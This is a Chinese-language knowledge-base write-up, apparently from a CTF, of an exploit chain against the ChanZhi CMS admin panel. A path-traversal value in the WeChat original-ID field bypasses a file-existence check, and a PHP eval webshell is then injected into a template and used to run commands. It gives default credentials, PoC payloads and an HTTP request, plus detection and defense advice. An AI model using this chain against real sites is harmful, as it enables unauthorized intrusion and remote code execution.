---
id: web-php-framework-chanzhi-wechat-qrcode-traversal-file-validation-bypass-template-rce
title: 蝉知 CMS 后台模板编辑文件验证绕过：公众号原始ID 目录穿越上传创建 fdbe.txt 目录，编辑模板写入 PHP 木马
type: scenario
domain: web
path: web/php/framework
technique: chanzhi-wechat-id-traversal-file-exists-bypass-template-rce
tags:
- php
- cms
- chanzhi
- file-upload
- path-traversal
- template
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V898
  verified_at: '2026-11-17T10:07:51+08:00'
  notes: 已对照原文与 18 张截图核对：图04 fdbe.txt 文件验证弹窗、图09 wechat_id.jpg 命名规律、图10 原始ID 设为 ../../../system/tmp/fdbe.txt/0、图11 img src 穿越路径、图12 模板写入 <?php eval(['whoami']);?> 保存成功、图13 首页 POST whoami=system(cat /flag) 回显均一致。修正穿越写入措辞与图号，并注明目录创建机制为截图推断。原 affected_versions 蝉知 7.7 为页面环境版本而非受影响区间，已按 brief clear。dedup 判 new（对比 kitecms/lmxcms/cmseasy 等其它 CMS 模板编辑卡，非同链）。未验证点：未复现、无服务端 mkdir 代码。
url: /docs/web/php/framework/web-php-framework-chanzhi-wechat-qrcode-traversal-file-validation-bypass-template-rce/
draft: false
kb_aliases:
- 蝉知 CMS 模板编辑
- chanzhi fdbe.txt 验证
- 微信原始ID 目录穿越
- 二维码上传目录穿越
- 蝉知后台 Getshell
---

## 一句话结论

蝉知 CMS 后台「编辑模板」保存前要求服务器存在 `/var/www/html/system/tmp/fdbe.txt`（文件验证），但微信设置的公众号「原始ID」会被直接用作二维码图片文件名且未过滤路径字符：把原始ID 设为 `../../../system/tmp/fdbe.txt/0` 后上传二维码，文件落到 `system/tmp/fdbe.txt/0.jpg`，`fdbe.txt` 被创建为目录而 `file_exists` 对目录同样返回 true，验证被绕过，随后在模板中插入一句话木马 Getshell。

## 原理

- **受限点**：后台「设计 → 编辑模板」点击保存时弹窗提示「请在服务器创建 /var/www/html/system/tmp/fdbe.txt 文件，如果存在该文件，使用编辑软件打开，重新保存一遍。」——服务端在保存模板前做存在性检查（文件验证），不存在则禁止编辑模板。
- **可控点**：后台「设置 → 微信设置 → 添加公众号」中「原始ID」（wechat_id）为用户可控字段；公众号列表的「二维码」上传功能会以该原始ID 作为存储文件名——正常上传后图片 URL 形如 `/data/wechat/wechat_id.jpg`，说明服务端把原始ID 直接拼进保存路径且未做 `../` 过滤。
- **穿越写入**：把原始ID 改为 `../../../system/tmp/fdbe.txt/0` 并上传一张二维码图片，保存路径变为 `data/wechat/../../../system/tmp/fdbe.txt/0.jpg`，规范化后即 `system/tmp/fdbe.txt/0.jpg`——`fdbe.txt` 被创建为**目录**（内含 `0.jpg`）。截图（图11）调试器中二维码 img src 已变为该穿越路径；随后模板编辑保存成功（图12）并取得 flag（图13），说明目录创建生效（该目录创建机制为结合截图的推断，原文未展示服务端 `mkdir` 代码）。
- **验证绕过本质**：PHP 的 `file_exists()` 对文件和目录都返回 true（`is_file()` 才区分文件），因此把 `fdbe.txt` 建成目录即可通过「文件存在」检查。
- **模板 RCE**：验证通过后编辑模板文件（如 `/var/www/html/system/tmp/template/default/common/header.html.php`），追加 `<?php eval($_POST['whoami']);?>` 并保存成功；模板每次渲染都会包含该 PHP 代码，访问站点首页 POST `whoami=system("cat /flag");` 即执行命令并回显。
- **前置条件**：后台账号。原文环境为弱口令 `admin/12345`；该 CMS 还默认存在 `demo/demo` 用户，同样可完成整个攻击过程。

## 触发条件

- 蝉知 CMS（原文 7.7），后台可登录（弱口令、默认 demo 用户或其它方式取得会话）。
- 后台微信设置可用：能添加公众号、修改原始ID、上传二维码。
- 模板目录可写，且模板编辑保存逻辑仅以 `file_exists('/var/www/html/system/tmp/fdbe.txt')` 作为放行条件。
- 上传文件名拼接原始ID 时未过滤路径穿越字符。

## 利用步骤

1. 登录后台（原文 admin/12345），尝试「设计 → 编辑模板」保存，确认出现 fdbe.txt 文件验证弹窗。
2. 进入「设置 → 微信设置 → 添加公众号」，随意填入微信名、Token 等，保存并点击「已完成接入」。
3. 编辑该公众号，把「原始ID」改为 `../../../system/tmp/fdbe.txt/0`，保存。
4. 在公众号列表点击「二维码」，上传任意一张 JPG 图片；文件被写入 `system/tmp/fdbe.txt/0.jpg`，`fdbe.txt` 目录创建成功。
5. 返回「设计 → 编辑模板 → 全局文件 → 头部」，在模板末尾插入 `<?php eval($_POST['whoami']);?>`，保存成功（验证已通过）。
6. 访问站点首页，POST `whoami=system("cat /flag");`（或任意命令），模板执行返回结果。

## PoC

原始ID 字段：

```text
../../../system/tmp/fdbe.txt/0
```

上传后图片路径（页面 img src 实测）：

```text
/data/wechat/../../../system/tmp/fdbe.txt/0.jpg
```

模板注入内容：

```php
<?php eval($_POST['whoami']);?>
```

利用请求：

```http
POST / HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

whoami=system("cat /flag");
```

## 变体与关联

- 同类绕过思路：把受检「文件」创建为目录骗过 `file_exists`，或利用上传接口的任意路径写；任何「后台上传文件名未过滤 + 前台存在性校验」的 CMS 都值得尝试。
- 同文章另一条链：切换「重要操作」验证方式为密保问题验证绕过同一限制，见 [[web-php-framework-chanzhi-important-operation-verification-switch-template-rce]]。
- 默认账号 `demo/demo` 同样可完成全链，说明默认账号未禁用会放大风险。

## 检测与防御

- 检测：微信设置里原始ID 出现 `../`、`/` 等路径字符；`system/tmp/` 等目录出现图片文件或异常目录；模板文件被追加 `eval`/`$_POST` 等代码特征；`data/wechat/` 路径访问日志含穿越片段。
- 防御：原始ID 等命名参数使用白名单（字母数字下划线）并做路径规范化，禁止穿越；上传目录固定且校验 realpath 前缀；模板编辑的文件验证改用 `is_file()` 并校验内容签名；模板目录只读或加入版本校验；删除/禁用默认 demo 用户，强制后台强口令与二次认证。
